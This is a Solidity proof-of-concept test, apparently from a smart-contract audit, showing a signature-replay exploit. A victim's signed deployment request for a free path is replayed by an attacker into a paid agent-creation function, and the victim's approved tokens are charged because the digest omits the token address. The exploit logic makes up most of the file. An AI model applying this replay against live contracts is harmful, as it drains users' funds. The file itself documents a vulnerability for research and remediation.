// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9002_L11_r2 is ExhibitHarness {
    address attacker = address(0xA77AC4);
    uint256 constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Owner configures a real payment token and a non-zero agent creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim is a normal user who approved the protocol's payment token.
        address victim = vm.addr(VICTIM_PK);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        bytes32 pid = keccak256("victim-project");
        string memory proposal = "base64Proposal";
        string memory url = "app.crestal.network";

        // Victim signs a deployment-request digest (intended for the free
        // createProjectIDAndDeploymentRequestWithSig path).
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the victim's signature into the paid entry point.
        // The digest does not bind tokenAddress, so the victim is charged.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, proposal, workerAddress, url, address(mockToken), sig);

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim was not charged via replayed signature");
    }
}
